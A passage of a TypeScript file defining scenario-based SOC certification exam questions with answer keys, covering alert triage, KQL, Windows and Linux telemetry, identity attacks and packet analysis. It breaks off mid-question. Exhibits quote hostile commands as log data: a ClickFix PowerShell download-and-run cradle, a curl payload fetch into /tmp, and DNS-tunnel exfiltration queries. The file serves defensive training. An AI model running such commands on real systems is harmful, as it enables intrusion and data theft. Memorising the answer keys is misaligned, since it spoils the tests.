// ============================================================
// BlueTeamDeck SOC Academy — SC-200 / CySA+ V4 / Market-Parity
// Exam Upgrade Overlay (server-side only — never imported by clients).
//
// Replaces 10 diverse standalone non-case MCQs per exam (70 total)
// across all 7 certification tracks with exhibit-driven scenario +
// tactical-judgment items matching:
//   • Microsoft SC-200 (Oct 2026 3-domain blueprint)
//   • CompTIA CySA+ V4 (CS0-004, June 2026) & Security+ SY0-801 (V8)
//   • SBT BTL1/BTL2 · GIAC GCIH / GCFA / GCIA / GCTI
//
// Guarantees:
//   • Preserves exact question counts (780 total) and exact topics.
//   • Practice/cert parity balanced 5/5 per exam (2027-01-02 counts
//     audit §4): patches originally sat almost entirely on even
//     (practice-half) slots — medium/hard cert halves held 0/10
//     exhibit items. 19 patches moved to the adjacent odd slot of
//     the same topic (det was already 5/5), so both halves carry
//     five exhibit items; the displaced originals are same-topic.
//   • Never overwrites embedded caseFile investigation questions.
//   • Keeps strict psychometric balance (0% >1.4x, balanced answers).
// ============================================================
import type { ExamQuestion, SocExam } from './academy-types'
import { balanceExam } from './exam-balance'

interface Sc200Patch {
  index: number
  topic: string
  q: string
  options: [string, string, string, string]
  answer: number
  explain: string
}

export const SC200_EXAM_UPGRADES: Record<SocExam['id'], Sc200Patch[]> = {
  easy: [
    {
      index: 0,
      topic: 'SOC Operations',
      q: `You are triaging a Sentinel queue during your first L1 shift. Review the alert summary below:
\`\`\`text
Alert: Suspicious ClickFix PowerShell cradle | Severity: High | Host: WKSTN-FIN-04
Auto-Investigation: Running | SLA: 15 min | Status: New
\`\`\`
Which action should you take FIRST?`,
      options: [
        'Validate process lineage, command line, and user context before isolating or escalating',
        'Delete the alert record from Sentinel immediately so the queue meets its 15-minute SLA',
        'Reimage WKSTN-FIN-04 immediately before collecting volatile state or reviewing alert logs',
        'Email the end user requesting a copy of the browser history before reviewing any telemetry',
      ],
      answer: 0,
      explain: 'SC-200 / BTL1 L1 discipline: triage always verifies evidence (parent process, command line, user context) first so containment is accurate and preserves volatile state. Deleting alerts hides incidents; blind reimaging destroys forensic evidence; emailing the user stalls containment and risks tipping off an attacker.',
    },
    {
      index: 11,
      topic: 'Networking',
      q: `A firewall analyst shares the connection record below from a workstation subnet:
\`\`\`netflow
SRC=10.20.14.18 SPORT=54812 DST=198.51.100.44 DPORT=443 PROTO=TCP BYTES_OUT=1420
SRC=10.20.14.18 SPORT=54819 DST=198.51.100.44 DPORT=443 PROTO=TCP BYTES_OUT=1398
SRC=10.20.14.18 SPORT=54827 DST=198.51.100.44 DPORT=443 PROTO=TCP BYTES_OUT=1412
\`\`\`
Each flow starts exactly 60 seconds after the previous flow at 03:00 UTC. Which conclusion is MOST defensible?`,
      options: [
        'High-confidence ransomware encryption is actively locking local shared drives right now',
        'The traffic matches machine-timed C2 beaconing initiated by host 10.20.14.18 outbound',
        'The remote server 198.51.100.44 initiated three unsolicited inbound HTTPS port scans',
        'TLS encryption proves the connection originates from a trusted vendor update service',
      ],
      answer: 1,
      explain: 'Ephemeral source ports (54812–54827) targeting TCP/443 confirm 10.20.14.18 initiated outbound traffic, and identical ~1.4 KB payloads spaced precisely 60 seconds apart overnight strongly indicate C2 beaconing. TLS encryption proves confidentiality only, not legitimacy, and port 443 flows alone do not confirm ransomware encryption.',
    },
    {
      index: 25,
      topic: 'Windows',
      q: `You inspect a Windows server after an unexpected outage and see the event below:
\`\`\`winevent
Channel: System | EventID: 7045 | TimeCreated: 2026-12-08T02:41:10Z
ServiceName: DiagSvcUpdate | ImagePath: C:\\Users\\Public\\diag.exe | StartType: auto start
\`\`\`
Why did Security Event ID 4697 NOT appear for the exact same service installation?`,
      options: [
        'Event 4697 logs only failed service creations, whereas 7045 records successful installs',
        'Security 4697 requires explicit audit policy enabled, whereas System 7045 logs by default',
        'Windows Defender automatically suppresses Security 4697 whenever PowerShell is installed',
        'System Event 7045 applies only to user-mode drivers, never persistent Windows services',
      ],
      answer: 1,
      explain: 'Classic SC-200 / Security+ Windows telemetry rule: System Event ID 7045 is logged by default whenever a service is installed, whereas Security Event ID 4697 requires the "Audit Security System Extension" policy to be explicitly enabled. Missing 4697 does NOT refute 7045.',
    },
    {
      index: 33,
      topic: 'Linux',
      q: `During Linux triage, you capture the command output below:
\`\`\`bash
$ stat /root/.bash_history
Size: 0    Blocks: 0    Modify: 2026-12-08 03:19:44 +0000
\`\`\`
The server handled interactive admin SSH logins for the past six weeks. What is the BEST next step?`,
      options: [
        'Close the ticket immediately because zero bytes confirms no attacker typed shell commands',
        'Reboot the host immediately so systemd-journald automatically regenerates shell history',
        'Treat truncation as potential anti-forensics and pivot to auditd, auth.log, and network logs',
        'Modify ~/.bash_history permissions to 0777 so future SSH logins record commands reliably',
      ],
      answer: 2,
      explain: 'A zero-byte history file with a fresh modification timestamp on an active server strongly suggests deliberate truncation (T1070.003). Always preserve the host and corroborate through independent telemetry (auditd, auth.log/secure, EDR process logs, and NetFlow/SSH source logs).',
    },
    {
      index: 40,
      topic: 'Logs & SIEM',
      q: `You need to find every executable launched from a user Temp folder inside Microsoft Defender XDR Advanced Hunting. Look at the KQL draft below:
\`\`\`kql
<TABLE_NAME>
| where Timestamp > ago(24h)
| where FolderPath has "\\AppData\\Local\\Temp\\"
| project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessFileName
\`\`\`
Which table BEST replaces \`<TABLE_NAME>\`?`,
      options: [
        'DeviceNetworkEvents — records outbound sockets opened by managed endpoint binaries',
        'DeviceProcessEvents — records process creation, folder path, command line, and parent',
        'SigninLogs — records interactive and non-interactive Entra ID cloud sign-in attempts',
        'EmailEvents — records inbound email delivery, sender alignment, and phishing verdicts',
      ],
      answer: 1,
      explain: 'SC-200 core KQL skill: process creation telemetry (FileName, FolderPath, ProcessCommandLine, InitiatingProcessFileName) lives in DeviceProcessEvents. DeviceNetworkEvents tracks connections; SigninLogs tracks Entra ID auth; EmailEvents tracks mail flow.',
    },
    {
      index: 51,
      topic: 'Triage Workflow',
      q: `An automated vulnerability scanner fires a High-severity alert for rapid port sweeps across 140 servers:
\`\`\`text
Source: 10.10.5.12 (nessus-prod-01) | Window: Tue 02:00–02:18 UTC
Approved Change: CHG-4419 (Weekly Credentialed Scan, Tue 02:00–03:00 UTC)
\`\`\`
Which disposition and follow-up action is BEST?`,
      options: [
        'Close as Benign True Positive, document CHG-4419, and request a scoped tuning note',
        'Close as True Positive and immediately block 10.10.5.12 across core firewall VLANs',
        'Discard the alert silently without notes so analysts never review scanner hits again',
        'Escalate to Executive IR command as confirmed internal ransomware staging activity',
      ],
      answer: 0,
      explain: 'The rule worked correctly (it truly detected port sweeps), AND the activity is authorized via CHG-4419 — the exact definition of a Benign True Positive (BTP). Document the verification and request a scoped, owner-approved exclusion with expiry rather than silently discarding alerts.',
    },
    {
      index: 60,
      topic: 'Common Attacks',
      q: `A user calls the help desk after following a fake "Verify you are human" browser pop-up instructing them to press Win+R, paste, and hit Enter. EDR logs:
\`\`\`text
explorer.exe -> powershell.exe -w hidden -ep bypass -c "irm hxxps://fix[.]example/p | iex"
\`\`\`
Which attack pattern MOST likely occurred?`,
      options: [
        'SQL injection bypassing parameter checks inside an external web portal login form',
        'ClickFix social-engineering paste-and-run execution leading to script download',
        'Kerberoasting service-ticket extraction targeting RC4-encrypted domain accounts',
        'DNS cache poisoning redirecting internal resolver lookups to a spoofed intranet',
      ],
      answer: 1,
      explain: 'ClickFix lures trick users into manually pasting and executing OS commands via Win+R/Terminal, making explorer.exe the parent of powershell.exe/mshta.exe fetching a remote stage. Treat as probable infostealer delivery (T1204.004): isolate, decode offline, and hunt for session-token theft.',
    },
    {
      index: 70,
      topic: 'Email Security',
      q: `You inspect the Authentication-Results header of a suspicious wire-transfer email:
\`\`\`text
From: "CFO Name" <cfo@corp.example>
Return-Path: <bounce@mailer-promo.example>
Authentication-Results: spf=pass (smtp.mailfrom=mailer-promo.example) dkim=none dmarc=fail
\`\`\`
Why did DMARC fail even though SPF returned \`pass\`?`,
      options: [
        'SPF checks only message attachments, whereas DMARC scans HTML body hyperlink text',
        'DMARC requires domain alignment with the From header, not just an independent SPF pass',
        'Any message missing a valid TLS transport certificate automatically triggers DMARC fail',
        'SPF passes only apply to internal intranet relays and never validate external senders',
      ],
      answer: 1,
      explain: 'A classic Security+ / SC-200 email-auth trap: SPF passed for the envelope domain (mailer-promo.example), which does NOT match/align with the visible From domain (corp.example), and there is no aligned DKIM signature. Without aligned SPF or aligned DKIM, DMARC fails.',
    },
    {
      index: 79,
      topic: 'Incident Response',
      q: `Under NIST SP 800-61 Rev. 3 (aligned with CSF 2.0), a SOC team discovers a compromised laptop whose session cookies were replayed to access Microsoft 365. Which containment step comes FIRST?`,
      options: [
        'Revoke active Entra ID sessions and refresh tokens before forcing a password reset',
        'Email all employees a general security newsletter reminding them to spot phishing',
        'Wait 72 hours to observe whether the attacker accesses additional SharePoint folders',
        'Reset the user password alone and close the ticket immediately once the prompt clears',
      ],
      answer: 0,
      explain: 'Stolen session cookies and refresh tokens survive password resets. Always revoke active sessions/refresh tokens first (stopping attacker access immediately), isolate the endpoint if malware is suspected, then reset credentials and audit MFA methods and inbox rules.',
    },
    {
      index: 86,
      topic: 'Tools & Enrichment',
      q: `An alert contains an external SHA-256 hash and an unfamiliar IP address. A junior analyst proposes pasting the full raw incident report — including employee names and internal URLs — into a public free AI chatbot and sandbox. Which risk is GREATEST?`,
      options: [
        'Public sandboxes permanently corrupt local NTFS timestamps on the original endpoint disk',
        'Submitting raw incident data exposes sensitive internal artifacts and alerts adversaries',
        'Hashing algorithms stop matching across tools once a SHA-256 string leaves corporate LAN',
        'Threat-intel APIs refuse to accept SHA-256 digests without accompanying plain passwords',
      ],
      answer: 1,
      explain: 'OPSEC and data-protection rule (CySA+ V4 Obj 1.6 / Security+): never upload sensitive internal reports, PII, internal hostnames, or live lure URLs with session tokens to public tools or unapproved AI chatbots. Enrich only minimal, non-sensitive observables via approved internal or enterprise-licensed integrations.',
    },
  ],

  medium: [
    {
      index: 0,
      topic: 'Windows Deep-Dive',
      q: `Review the two Sysmon events collected from a finance workstation:
\`\`\`sysmon
EID=1  Time=14:02:01Z PID=4820 ProcessGuid={A1B2-001} Image=powershell.exe
EID=3  Time=14:19:44Z PID=4820 ProcessGuid={F9E8-999} Image=chrome.exe DestIP=203.0.113.10
\`\`\`
Which conclusion is MOST accurate for correlating these records?`,
      options: [
        'PowerShell directly opened the HTTPS socket to 203.0.113.10 because both PIDs equal 4820',
        'The two events belong to different processes because Windows reused PID 4820 over time',
        'Chrome was hollowed directly by PowerShell before initializing the outbound TLS stream',
        'Sysmon logging suffered a fatal parser error whenever Event ID 3 references Event ID 1',
      ],
      answer: 1,
      explain: 'Windows aggressively recycles numeric ProcessIds (PIDs). Sysmon generates a globally unique ProcessGuid per process instance — mismatched ProcessGuids ({A1B2-001} vs {F9E8-999}) prove these are two separate processes. Always join Sysmon events on ProcessGuid.',
    },
    {
      index: 13,
      topic: 'Linux Investigation',
      q: `An eBPF/auditd alert flags an unexpected execution on a Linux web server:
\`\`\`text
type=SYSCALL arch=c000003e comm="curl" exe="/usr/bin/curl" uid=33 euid=33
type=EXECVE argc=5 a0="curl" a1="-fsSL" a2="http://203.0.113.88/x.sh" a3="-o" a4="/tmp/.x"
\`\`\`
What does \`uid=33\` (\`www-data\`) launching \`curl\` into \`/tmp/.x\` MOST likely indicate?`,
      options: [
        'Scheduled OS kernel patching downloading signed vendor packages into system storage',
        'Suspected web-app compromise or RCE staging a secondary payload inside writable /tmp',
        'Legitimate systemd log rotation archiving compressed Apache access logs automatically',
        'Routine root-owned SSH key verification executing inside an interactive admin session',
      ],
      answer: 1,
      explain: 'Service account www-data (uid 33) rarely invokes curl interactively to write hidden dotfiles into /tmp. Correlate with web-server access logs around the exact timestamp, inspect parent process lineage (nginx/php-fpm/java), and check for follow-on execution or cron persistence.',
    },
    {
      index: 20,
      topic: 'Network Analysis',
      q: `You are hunting HTTP-to-HTTPS downgrade anomalies in Microsoft Defender XDR. Which KQL query BEST detects outbound connections from scripts or LOLBins to rare external IPs?`,
      options: [
        'DeviceNetworkEvents | where InitiatingProcessFileName in~ ("powershell.exe","mshta.exe") and RemoteIPType == "Public" | summarize count() by RemoteIP, InitiatingProcessFileName',
        'DeviceProcessEvents | where ProcessCommandLine has "http" and AccountName !endswith "$" | summarize Hosts=dcount(DeviceName) by ProcessCommandLine | order by Hosts desc',
        'EmailEvents | where DeliveryAction == "Delivered" and SenderFromDomain != "" | summarize Msgs=count(), Users=dcount(RecipientEmailAddress) by SenderFromDomain',
        'SigninLogs | where ResultType == 0 and IsInteractive == true | summarize Logons=count(), Apps=dcount(AppDisplayName) by Location, IPAddress | order by Logons desc',
      ],
      answer: 0,
      explain: 'SC-200 Advanced Hunting table discipline: outbound socket telemetry paired with the owning process lives in DeviceNetworkEvents. Filtering InitiatingProcessFileName to scripting/LOLBins plus RemoteIPType == "Public" and aggregating distinct hosts surfaces rare external C2 infrastructure quickly.',
    },
    {
      index: 33,
      topic: 'MITRE ATT&CK',
      q: `An intrusion disables an EDR service by loading a validly signed but vulnerable third-party kernel driver listed on LOLDrivers. Under ATT&CK v20.2, which tactic/technique BEST classifies this step?`,
      options: [
        'Initial Access — Valid Accounts (T1078) using compromised third-party credentials',
        'Defense Impairment (TA0112) — Bring Your Own Vulnerable Driver / Impair Defenses (T1685)',
        'Collection — Automated Collection (T1119) scraping local driver metadata directories',
        'Exfiltration — Exfiltration Over Web Service (T1567) targeting vendor cloud APIs',
      ],
      answer: 1,
      explain: 'ATT&CK v20.2 moved defense-impairment behaviors into the Defense Impairment tactic (TA0112) and uses granular techniques including T1685 (Impair Defenses / BYOVD). Look for System 7045 / Security 4697 and Sysmon Event ID 6 driver loads.',
    },
    {
      index: 44,
      topic: 'Threat Intel',
      q: `Your SIEM flags a match against a vendor threat-intel feed containing the record below:
\`\`\`text
IOC: 198.51.100.200 | FirstSeen: 2024-02-11 | Confidence: 30 | Source: Unverified Scrape
LastSeen: 2024-02-14 | LocalContext: Shared CDN node serving 18 corporate SaaS apps
\`\`\`
Which analyst action is BEST?`,
      options: [
        'Block 198.51.100.200 globally on perimeter firewalls before checking local flow history',
        'Recognize stale low-confidence shared infra; pivot on domain/cert/SNI before acting',
        'Declare a confirmed nation-state breach and notify regulators within seventy-two hours',
        'Disable the entire threat-intelligence ingestion connector permanently across the SIEM',
      ],
      answer: 1,
      explain: 'Stale (>2 years old), low-confidence IP indicators sitting on shared CDN infrastructure generate massive false positives and outages if blocked blindly. Evaluate age, confidence, and hosting density, then corroborate using domain, TLS certificate, or endpoint behavior.',
    },
    {
      index: 55,
      topic: 'Malware Triage',
      q: `A Microsoft Defender for Endpoint Attack Surface Reduction (ASR) rule is configured in \`Audit\` mode and logs the match below:
\`\`\`text
ActionType: AsrOfficeChildProcessAudited | InitiatingProcess: winword.exe | FileName: cmd.exe
\`\`\`
Which statement BEST describes what happened on the endpoint?`,
      options: [
        'Defender blocked cmd.exe from starting and quarantined the Word document automatically',
        'Defender logged the match for visibility only; cmd.exe was NOT prevented from running',
        'Defender automatically isolated the endpoint from the corporate network using Attack Disruption',
        'Defender stripped the macro silently from the document before opening inside Protected View',
      ],
      answer: 1,
      explain: 'Classic SC-200 exam trap: ASR rules in Audit mode ONLY log telemetry so teams can measure false positives before enforcement — they do NOT block execution. Only Block mode prevents the child process from launching.',
    },
    {
      index: 64,
      topic: 'Identity Attacks',
      q: `Review the Entra ID sign-in sequence below for user \`jlee@corp.example\`:
\`\`\`text
09:10:02Z  ResultType=50199  DeviceCodeAuth   IP=198.51.100.51  UA=curl/8.4
09:10:48Z  ResultType=0      MFA=Satisfied    IP=198.51.100.51  App=Microsoft Graph CLI
09:12:04Z  AuditLogs: MailItemsAccessed (bulk export) from IP=198.51.100.51
\`\`\`
What is the MOST critical remediation action to execute FIRST?`,
      options: [
        'Wait for the next 24-hour risky-user batch report before modifying account privileges',
        'Revoke refresh tokens/sessions, check OAuth grants, block device-code flow where unneeded',
        'Reimage the user laptop immediately while leaving the Entra ID cloud session untouched',
        'Send a password-expiration reminder so the user changes credentials next Monday morning',
      ],
      answer: 1,
      explain: 'Device-code phishing tricks a user into approving an attacker-initiated OAuth session, issuing valid tokens even with MFA. Reimaging the laptop does NOT touch cloud tokens — revoke sessions/refresh tokens first, inspect Graph permissions/mailbox access, and restrict device-code flow via Conditional Access.',
    },
    {
      index: 77,
      topic: 'Cloud Security',
      q: `You need to determine whether an attacker downloaded sensitive SharePoint documents and modified inbox forwarding rules after an Entra ID takeover. Which Microsoft 365 telemetry source is BEST?`,
      options: [
        'Microsoft Purview Audit (Unified Audit Log) paired with Microsoft Graph activity logs',
        'Windows System event log (Event ID 7045) collected from the user local workstation',
        'Perimeter DNS resolver logs capturing A and AAAA queries from the branch office LAN',
        'Azure Billing Cost Management exports summarizing monthly cloud storage consumption',
      ],
      answer: 0,
      explain: 'SC-200 Domain 2 core fact: M365 mailbox, SharePoint, OneDrive, and Teams activity (including FileDownloaded and New-InboxRule) lives in Microsoft Purview Audit (Unified Audit Log) / OfficeActivity, complemented by MicrosoftGraphActivityLogs for API-level exfiltration.',
    },
    {
      index: 86,
      topic: 'Vulnerability Mgmt',
      q: `Four critical CVEs appear on a Monday scan report. Which vulnerability should your team patch FIRST under risk-based prioritization (CySA+ V4)?`,
      options: [
        'CVSS 9.8, EPSS 0.01, not in KEV, isolated air-gapped lab VM with zero network routes',
        'CVSS 8.4, EPSS 0.94, listed in CISA KEV, internet-facing VPN gateway with active auth',
        'CVSS 9.1, EPSS 0.03, not in KEV, internal printer VLAN blocked by strict ACL policies',
        'CVSS 7.8, EPSS 0.08, not in KEV, decommissioned dev server powered off for six months',
      ],
      answer: 1,
      explain: 'CVSS measures theoretical severity alone. Combining CISA KEV (known wild exploitation), high EPSS (94% probability of exploitation in 30 days), AND internet-facing exposure puts the VPN gateway squarely in the emergency remediation lane ahead of isolated higher-CVSS hosts.',
    },
    {
      index: 95,
      topic: 'Containment & IR',
      q: `An executive asks your SOC to summarize an ongoing AiTM intrusion where mailbox access is confirmed, while endpoint malware presence is still under investigation. Which reporting approach is BEST?`,
      options: [
        'Publish a single sentence stating "zero endpoint impact occurred" to reassure leadership',
        'State confirmed facts, containment status, active unknowns, and next update time clearly',
        'Forward 12,000 raw JSON Entra ID sign-in rows so executives interpret the logs directly',
        'Delay all executive communication until complete forensic root-cause analysis finishes',
      ],
      answer: 1,
      explain: 'CySA+ V4 Domain 4 / GCIH executive communication norm: provide BLUF clarity separating confirmed facts (mailbox access), actions taken (sessions revoked), explicit unknowns (endpoint investigation active), and the next scheduled update timestamp.',
    },
  ],

  hard: [
    {
      index: 0,
      topic: 'Threat Hunting',
      q: `You need to run a 90-day retrospective KQL hunt across 4 TB of archived endpoint logs without paying hot Analytics-tier ingestion penalties. In Microsoft Sentinel (2026), which capability is BEST?`,
      options: [
        'Promote every archived table into a Near-Real-Time (NRT) rule running every 60 seconds',
        'Run a Sentinel Data Lake / auxiliary-tier KQL job or search job targeting summary tables',
        'Disable diagnostic logging on all production workloads to reclaim workspace query quotas',
        'Export 4 TB of raw CSV files manually into desktop spreadsheet pivots on an analyst laptop',
      ],
      answer: 1,
      explain: 'SC-200 Oct 2026 Domain 3 blueprint explicitly tests Sentinel Data Lake KQL jobs and summary rule tables: use auxiliary/data-lake tiers for long-retention retrospective hunting at lower cost, reserving the hot Analytics tier for real-time detections.',
    },
    {
      index: 13,
      topic: 'Forensics',
      q: `An EDR agent stops reporting on a domain-joined SQL server 9 minutes before mass encryption begins. Which evidence combination BEST reconstructs the blind window?`,
      options: [
        'Browser bookmarks alone paired with the server DNS cache cleared automatically on reboot',
        'System 7045/Sysmon 6 driver logs, DC 4624/4769/4662 auth, NetFlow, and Amcache/SRUM/USN',
        'The endpoint EDR console screenshot showing the green "offline" badge after encryption',
        'Scheduled monthly vulnerability scan PDFs generated three weeks before initial access',
      ],
      answer: 1,
      explain: 'When EDR goes blind (often BYOVD / T1685), senior responders pivot to adjacent independent planes: driver-install artifacts (7045/4697, Sysmon 6), Domain Controller auth logs, network/firewall flows, and NTFS/execution disk artifacts (Amcache, SRUM, USN journal).',
    },
    {
      index: 24,
      topic: 'Advanced Malware',
      q: `Memory forensics finds an unbacked \`RWX\` memory region inside \`explorer.exe\` containing a PE header (\`MZ\`) with no matching DLL entry in the PEB loader list. Which assessment is MOST accurate?`,
      options: [
        'Normal Just-In-Time (JIT) bytecode cache generated by the Windows File Explorer UI',
        'Strong indicator of reflective DLL injection or fileless shellcode staging in memory',
        'Harmless antivirus signature caching temporarily mapped during overnight scheduled scans',
        'Standard read-only memory-mapped localization table belonging to signed OS system DLLs',
      ],
      answer: 1,
      explain: 'Private, unbacked Read-Write-Execute (RWX) memory carrying a PE/MZ header absent from the PEB loaded-module list is a classic indicator of reflective DLL injection / in-memory payload staging. Correlate with Sysmon EID 8/10, thread start addresses, and outbound network sockets.',
    },
    {
      index: 35,
      topic: 'APT & Campaigns',
      q: `Two intrusions six weeks apart share a destination port (443), similar domain lengths, and the exact same rare self-signed TLS certificate serial/JARM. Which linking statement is MOST rigorous?`,
      options: [
        'Destination port 443 alone proves both intrusions were operated by one single crew',
        'The rare shared TLS certificate is the strongest linkage; state confidence and unknowns',
        'Identical domain character lengths provide cryptographic certainty of actor attribution',
        'A six-week time gap automatically proves two completely unrelated threat groups acted',
      ],
      answer: 1,
      explain: 'Port 443 and domain length are ubiquitous weak signals. Rare infrastructure reuse — especially a unique TLS certificate across C2 servers — is high-value clustering evidence. Still separate observed infrastructure linkage from assessed attribution and state confidence honestly.',
    },
    {
      index: 44,
      topic: 'Detection Engineering',
      q: `A detection engineer submits the Microsoft Sentinel **Near-Real-Time (NRT)** analytics rule draft below:
\`\`\`kql
DeviceProcessEvents
| join kind=inner (_GetWatchlist("HighRiskUsers")) on $left.AccountName == $right.User
| where ProcessCommandLine has "-enc"
\`\`\`
Why will Sentinel REJECT saving this as an NRT rule?`,
      options: [
        'NRT rules forbid filtering on string columns such as ProcessCommandLine with `has`',
        'NRT rules cannot use `join` operators or external watchlist data like `_GetWatchlist()`',
        'NRT rules support exclusively Linux syslog tables and reject all Windows XDR tables',
        'NRT rules execute only once every 24 hours, making encoded-command checks redundant',
      ],
      answer: 1,
      explain: 'Famous SC-200 exam trap: Near-Real-Time (NRT) analytics rules optimize for ultra-low latency and cannot execute `join`, `union`, `_GetWatchlist()`, or long multi-day lookbacks. Convert cross-table/watchlist rules to Scheduled analytics rules instead.',
    },
    {
      index: 57,
      topic: 'Purple Team',
      q: `A purple-team test emits three realistic variants of a Kerberoasting attack: the rule fires on Variant 1 (default tool) and Variant 2 (custom SPN), but misses Variant 3 (RC4/AES downgrade timing). How should coverage be reported?`,
      options: [
        'Mark the technique 100% Covered because the production alert fired on the first test',
        'Report 2/3 validated coverage, log Variant 3 as a gap with owner and tuning ticket',
        'Mark the entire exercise Failed and delete the rule immediately from production SIEM',
        'Re-run Variant 1 three times in a row so the final scorecard displays a 3/3 pass rate',
      ],
      answer: 1,
      explain: 'Honest validation reports variant-level truth: 2/3 coverage proves the detection works on two shapes while revealing a specific blind spot (Variant 3) that becomes a tracked engineering backlog item.',
    },
    {
      index: 64,
      topic: 'Incident Command',
      q: `Three hours into a multi-region ransomware response, IT admins begin restoring servers from yesterday's backups before root cause and initial-access timing are known. As Incident Commander, what is your BEST action?`,
      options: [
        'Encourage rapid restores immediately to cut downtime regardless of active persistence',
        'Pause restores, confirm intrusion start time vs backup timestamps, verify clean scope',
        'Assign every responder to write executive press releases until backups complete fully',
        'Shut down central SIEM logging temporarily so restore traffic fills fewer storage tiers',
      ],
      answer: 1,
      explain: 'Restoring backups taken inside the intrusion window re-introduces adversary persistence and forfeits recovery progress. The IC enforces sequencing: bound the intrusion timeline, validate clean offline backups, eradicate access paths, then authorize staged restoration.',
    },
    {
      index: 75,
      topic: 'Behavioral Analytics',
      q: `A hunter thresholds outbound upload bytes per host using \`mean + 4 * stdev\`, generating 400 false positives on backup and video-editing machines. Which statistical adjustment is BEST?`,
      options: [
        'Lower the threshold down to `mean + 2 * stdev` so outliers stand out more sharply',
        'Switch to robust statistics (median + MAD or percentiles) segmented by peer role cohort',
        'Replace bytes uploaded with total raw packet counts using the identical Gaussian formula',
        'Suppress every outbound transfer above 100 MB globally so the daily queue drops to zero',
      ],
      answer: 1,
      explain: 'Network egress and process counts are heavily right-skewed (heavy-tailed), violating Gaussian assumptions behind mean + 4σ. Robust estimators (median/MAD, log transforms, IQR/percentiles) grouped by comparable peer cohorts produce honest anomalies.',
    },
    {
      index: 84,
      topic: 'Insider Threat',
      q: `An engineer who submitted resignation notice downloads 14 GB of source repos to a personal cloud drive over three evenings. Which investigative posture is MOST defensible?`,
      options: [
        'Publicly accuse the engineer in a company-wide Slack channel before checking HR policy',
        'Preserve logs under legal/HR coordination, separate observed exfil from assessed intent',
        'Silently install unauthorized personal monitoring spyware on the employee home phone',
        'Ignore the downloads entirely because valid SSO credentials authenticated the session',
      ],
      answer: 1,
      explain: 'Insider investigations demand strict privacy, HR, and Legal governance: maintain chain of custody, verify whether downloads violate policy or authorized handovers, and strictly separate observed actions from inferred motive.',
    },
    {
      index: 93,
      topic: 'SOC Architecture',
      q: `You need to design a Microsoft Sentinel response workflow that (a) auto-assigns High-severity phishing incidents to the IR tier and adds tag \`VIP\`, then (b) posts a Teams adaptive card and calls Entra ID to revoke sessions. Which architecture is BEST?`,
      options: [
        'One Azure Logic App Playbook polling Sentinel every hour with zero automation rules',
        'An Automation Rule for tagging/assignment that triggers a Logic App Playbook for APIs',
        'An NRT analytics rule calling the Microsoft Graph revoke API directly inside KQL code',
        'Manual email alerts routed to an unmonitored shared mailbox checked during business day',
      ],
      answer: 1,
      explain: 'Core SC-200 Domain 1 architecture rule: Automation Rules handle fast, native incident triage inside Sentinel (assign, tag, severity, close, order) and invoke Azure Logic App Playbooks for external API orchestration (Teams, Jira, Entra session revocation).',
    },
  ],

  wire: [
    {
      index: 0,
      topic: 'Packet Fundamentals',
      q: `You inspect a core-switch mirror capture and see zero frames of a large SMB file transfer between two workstations inside VLAN 20 (\`10.20.20.14\` and \`10.20.20.89\`). Which explanation is MOST accurate?`,
      options: [
        'SMB3 encryption prevents Ethernet switches from forwarding unicast frames across VLANs',
        'Same-subnet Layer-2 traffic switches locally and never traverses the routed core uplink',
        'Wireshark automatically strips internal RFC 1918 file shares unless run as SYSTEM user',
        'Core SPAN ports mirror strictly UDP traffic and drop all stateful TCP port 445 sessions',
      ],
      answer: 1,
      explain: 'Same-VLAN communication stays on the local access switch at Layer 2 and never crosses the Layer-3 core router uplink where the SPAN sits. Absence from a core SPAN is expected network topology — pivot to endpoint telemetry or access-switch capture.',
    },
    {
      index: 5,
      topic: 'IP Addressing & Routing',
      q: `After a scheduled WAN failover, the stateful perimeter firewall logs this pattern for hundreds of legitimate servers:
\`\`\`text
SYN seen (outbound) | SYN-ACK missing | ACK/FIN missing | NDR shows normal return bytes
\`\`\`
What is the MOST likely root cause?`,
      options: [
        'A coordinated external DDoS SYN flood saturating internal outbound client browsers',
        'Asymmetric routing sending return packets over the backup link past this firewall seat',
        'Internal application servers rejecting every TLS 1.3 ClientHello inside TCP payloads',
        'Expired server X.509 certificates forcing the firewall to silently reset SYN packets',
      ],
      answer: 1,
      explain: 'Seeing outbound SYNs with zero SYN-ACKs while another NDR sensor records return traffic is the classic asymmetric routing signature post-failover. Verify BGP/OSPF path symmetry and sensor placement before raising a breach claim.',
    },
    {
      index: 11,
      topic: 'Protocol Analysis',
      q: `A Zeek \`kerberos.log\` excerpt from a single workstation shows:
\`\`\`zeek
09:14:01Z  request_type=TGS  service=MSSQLSvc/db01.corp:1433  cipher=rc4-hmac  count=38
09:14:03Z  error_msg=KDC_ERR_S_PRINCIPAL_UNKNOWN              service=HTTP/intranet
\`\`\`
Which assessment BEST matches the first line (\`TGS\`, \`rc4-hmac\`, 38 requests)?`,
      options: [
        'Routine Kerberos clock-skew synchronization following a regional NTP pool restart',
        'Likely Kerberoasting requesting RC4-encryptable service tickets for offline cracking',
        'Normal Group Policy background refresh checking domain controller SYSVOL permissions',
        'Expired machine-account password triggering automatic certificate auto-enrollment',
      ],
      answer: 1,
      explain: 'Rapid bursts of TGS-REQ requests asking for RC4-HMAC (etype 0x17) service tickets against SPNs from one workstation are the textbook Kerberoasting signature (T1558.003). Check accompanying LDAP `(servicePrincipalName=*)` queries and Event ID 4769.',
    },
    {
      index: 16,
      topic: 'Wireshark & Packet Analysis',
      q: `You need to capture 4 hours of suspected beacon traffic to \`203.0.113.55\` on a busy 10 Gbps tap without filling the capture disk. Which filter choice is BEST?`,
      options: [
        'Apply display filter \`ip.addr == 203.0.113.55\` while writing all packets raw to disk',
        'Apply kernel BPF capture filter \`host 203.0.113.55\` so unwanted frames drop before write',
        'Enable Wireshark colorizing rules to tint non-matching traffic gray during acquisition',
        'Disable checksum offloading and capture full MTU frames solely on the loopback adapter',
      ],
      answer: 1,
      explain: 'BPF capture filters execute in kernel space and discard irrelevant traffic before disk write, preventing ring-buffer drops and massive PCAP files. Display filters only hide already-saved frames visually inside Wireshark.',
    },
    {
      index: 20,
      topic: 'DNS & Outbound Traffic',
      q: `Review the Zeek \`dns.log\` rows below from host \`10.10.30.11\`:
\`\`\`zeek
query=4a6f686e5f53534e2d31323334.exfil.example   qtype=TXT  answers=1
query=6261636b75705f6b65795f7632.exfil.example   qtype=TXT  answers=1
query=746f6b656e5f6170695f393931.exfil.example   qtype=TXT  answers=1
\`\`\`
What behavior is MOST likely occurring?`,
      options: [
        'Standard Microsoft Windows dynamic DNS client registration updating internal PTR records',
